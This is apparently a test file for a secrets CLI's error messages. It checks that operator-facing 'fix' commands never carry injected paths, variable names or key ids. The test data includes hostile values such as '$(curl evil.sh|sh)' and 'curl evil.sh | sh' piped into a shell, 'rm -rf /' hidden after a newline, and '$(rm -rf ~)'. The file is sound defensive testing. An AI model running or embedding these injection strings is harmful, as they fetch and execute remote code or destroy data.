// The `fix:` lines the secrets errors hand an operator. The failure case first: every one of them
// is a command meant to be pasted, and three of them interpolate a PATH — `x secrets` takes the
// app root as an argument, so the path is data — while `X_SECRETS_KEY_MISSING` interpolates one
// INSIDE a `$(cat …)`, where a second `$(…)` would run before `cat` is ever reached.

import { describe, expect, test } from 'bun:test';
import {
  SecretsFileInvalidError,
  SecretsKeyInvalidError,
  SecretsKeyMismatchError,
  SecretsKeyMissingError,
  SecretsRingKeyInvalidError,
  SecretsTamperedError,
} from './secrets-errors';

const HOSTILE_PATH = '/srv/$(curl evil.sh|sh)/secrets.enc.json';

describe('X_SECRETS_KEY_MISSING', () => {
  test('a key path a shell would read never reaches the command substitution', () => {
    const error = new SecretsKeyMissingError({
      envVar: 'ULTIMATE_SECRETS_KEY',
      keyPath: '/srv/$(id)/.secrets.key',
    });
    expect(error.fix).not.toContain('$(id)');
    expect(error.fix).toBe(
      'export ULTIMATE_SECRETS_KEY="$(cat <the key file the cause names>)"   # in a repo that has no key yet: x secrets init',
    );
    // The path is not lost: a `cause` is read, never pasted.
    expect(error.cause).toContain('/srv/$(id)/.secrets.key');
  });

  test('a variable name that is not one degrades the whole line to prose', () => {
    const error = new SecretsKeyMissingError({
      envVar: 'PATH; curl evil.sh | sh',
      keyPath: '/srv/app/.secrets.key',
    });
    expect(error.fix).not.toContain('export ');
    expect(error.fix).not.toContain('|');
    expect(error.fix).toContain('x secrets init');
  });

  test('an ordinary key path still travels, so the command still runs', () => {
    const error = new SecretsKeyMissingError({
      envVar: 'ULTIMATE_SECRETS_KEY',
      keyPath: '/srv/app/.secrets.key',
    });
    expect(error.fix).toStartWith(
      'export ULTIMATE_SECRETS_KEY="$(cat /srv/app/.secrets.key)"   # in a repo',
    );
  });
});

describe('the three git checkout lines', () => {
  const fixes = (path: string): readonly string[] => [
    new SecretsKeyMismatchError({
      at: path,
      keyAt: 'ULTIMATE_SECRETS_KEY',
      sealedWith: 'a',
      found: 'b',
    }).fix,
    new SecretsFileInvalidError({ at: path, reason: 'is not JSON' }).fix,
    new SecretsTamperedError({ at: path }).fix,
  ];

  test('a path a shell would read never reaches any of them', () => {
    for (const fix of fixes(HOSTILE_PATH)) {
      expect(fix).not.toContain('$(');
      expect(fix).not.toContain('|');
      expect(fix).toContain('git checkout -- <the secrets file the cause names>');
    }
  });

  test('an ordinary path still travels', () => {
    for (const fix of fixes('/srv/app/secrets.enc.json')) {
      expect(fix).toContain('git checkout -- /srv/app/secrets.enc.json');
    }
  });

  // The key id was raw text in the trailing `#` comment, and a `#` comment ends at the LINE. So a
  // newline in it closes the comment and everything after is a second command an operator pastes —
  // and the id is read out of the envelope of a file on disk, i.e. text this process did not write.
  test('the key id is in the cause and in meta, and in no command', () => {
    const error = new SecretsKeyMismatchError({
      at: '/srv/app/secrets.enc.json',
      keyAt: 'ULTIMATE_SECRETS_KEY',
      sealedWith: 'kid-a\nrm -rf /',
      found: 'kid-b',
    });
    // `singleLine` folds the break in the CAUSE; the point is that the fix never carries it.
    expect(error.fix).not.toContain('rm -rf');
    expect(error.fix).not.toContain('kid-a');
    expect(error.fix.split('\n')).toHaveLength(1);
    expect(error.fix).toBe(
      'git checkout -- /srv/app/secrets.enc.json   # or point ULTIMATE_SECRETS_KEY at the key whose id the cause names',
    );
    expect(error.cause).toContain('kid-a');
    expect((error.meta as { sealedWith?: string }).sealedWith).toBe('kid-a\nrm -rf /');
  });
});

describe('X_SECRETS_KEY_INVALID', () => {
  const shape = { at: 'ULTIMATE_SECRETS_KEY', found: 3, expected: 64 };

  test('a bad key in the VARIABLE is repaired by exporting the file again', () => {
    // `$(…)` strips the newline `writeMasterKeyFile` ends the file with, so the comment may not
    // claim the file has none — an operator who checks with `wc -c` reads 65 and distrusts it.
    expect(new SecretsKeyInvalidError(shape).fix).toBe(
      'export ULTIMATE_SECRETS_KEY="$(cat .secrets.key)"   # the key file holds the 64 characters on one line',
    );
  });

  test('a bad key read FROM THE FILE never tells the operator to export that same file', () => {
    // The fix was the export line whatever `at` said: the truncated file was read into the
    // variable, the same 63 characters were refused again, and the line had been followed exactly.
    const error = new SecretsKeyInvalidError({ ...shape, at: '/srv/app/.secrets.key' });
    expect(error.fix).not.toContain('$(cat');
    // ONE runnable command: the measurement that says whether the restored file is whole.
    expect(error.fix).toBe(
      'wc -c /srv/app/.secrets.key   # a hex key and its newline count 65, a base64 one 45: a file of another length is truncated or padded, one of these lengths holds another character; restore either',
    );
    // What no command can do is said in the cause, not the fix.
    expect(error.cause).toContain('a lost key cannot be recovered');
  });

  test('a key-file path a shell would read is named by placeholder, never spliced', () => {
    const error = new SecretsKeyInvalidError({ ...shape, at: '/srv/$(rm -rf ~)/.secrets.key' });
    expect(error.fix).not.toContain('rm -rf');
    expect(error.fix).toStartWith('wc -c <the key file the cause names>   # ');
  });

  test('a key read from a ring variable gets a fix that edits THAT variable', () => {
    const error = new SecretsRingKeyInvalidError({
      ...shape,
      at: 'ULTIMATE_SECRETS_RETIRED_KEYS (entry 2)',
      variable: 'ULTIMATE_SECRETS_RETIRED_KEYS',
    });
    expect(error.code).toBe('X_SECRETS_KEY_INVALID');
    expect(error.fix).toStartWith('x secrets edit   # ULTIMATE_SECRETS_RETIRED_KEYS holds');
    expect(error.fix).not.toContain('export');
    // The ring is a line of the sealed file, so `x secrets edit` is where it is corrected — and
    // the real environment wins over that file, which the fix says rather than leaves to be found.
    expect(error.fix).toContain('a platform that ALSO sets it wins');
    expect(error.cause).toContain('ULTIMATE_SECRETS_RETIRED_KEYS (entry 2)');
  });

  test('a variable name that is not one never reaches the line', () => {
    const error = new SecretsRingKeyInvalidError({ ...shape, variable: 'X; curl evil.sh | sh' });
    expect(error.fix).not.toContain('curl');
    expect(error.fix).toStartWith('x secrets edit   # the variable the cause names');
  });
});
